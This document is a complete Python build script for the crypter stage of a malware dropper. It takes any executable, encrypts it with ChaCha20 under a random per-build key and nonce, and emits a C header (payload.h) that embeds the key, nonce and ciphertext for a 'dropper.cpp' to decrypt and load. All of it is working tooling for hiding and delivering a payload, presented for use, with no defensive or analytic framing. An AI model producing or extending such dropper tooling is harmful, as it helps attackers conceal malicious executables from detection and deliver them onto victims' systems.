"""Generate payload.h for dropper.cpp from a payload executable.

The dropper carries its payload ChaCha20-encrypted under a fresh random
256-bit key (and 96-bit nonce) generated at build time; there is no fixed
seed.  See load_payload() in dropper.cpp.

Usage:
  python make_payload.py <payload.exe> [payload.h]
"""
import os
import sys

import umbra_crypto


def c_array(name, data):
    out = ["static const unsigned char %s[%d] = {" % (name, len(data))]
    for i in range(0, len(data), 16):
        out.append("\t" + ", ".join("0x%02X" % b for b in data[i:i + 16]) + ",")
    out.append("};")
    return "\n".join(out)


def main(argv):
    if len(argv) < 2:
        print(__doc__, file=sys.stderr)
        return 1
    src = argv[1]
    dst = argv[2] if len(argv) > 2 else "payload.h"
    data = open(src, "rb").read()
    key = os.urandom(umbra_crypto.KEY_SIZE)
    nonce = os.urandom(12)
    enc = umbra_crypto.chacha20_xor(data, key, nonce)
    with open(dst, "w") as f:
        f.write("#pragma once\n\n")
        f.write(c_array("PAYLOAD_KEY", key) + "\n\n")
        f.write(c_array("PAYLOAD_NONCE", nonce) + "\n\n")
        f.write(c_array("PAYLOAD", enc) + "\n\n")
        f.write("#define PAYLOAD_LEN %d\n" % len(enc))
    print("%s -> %s (%d bytes, random 256-bit key)" % (src, dst, len(enc)))
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv))
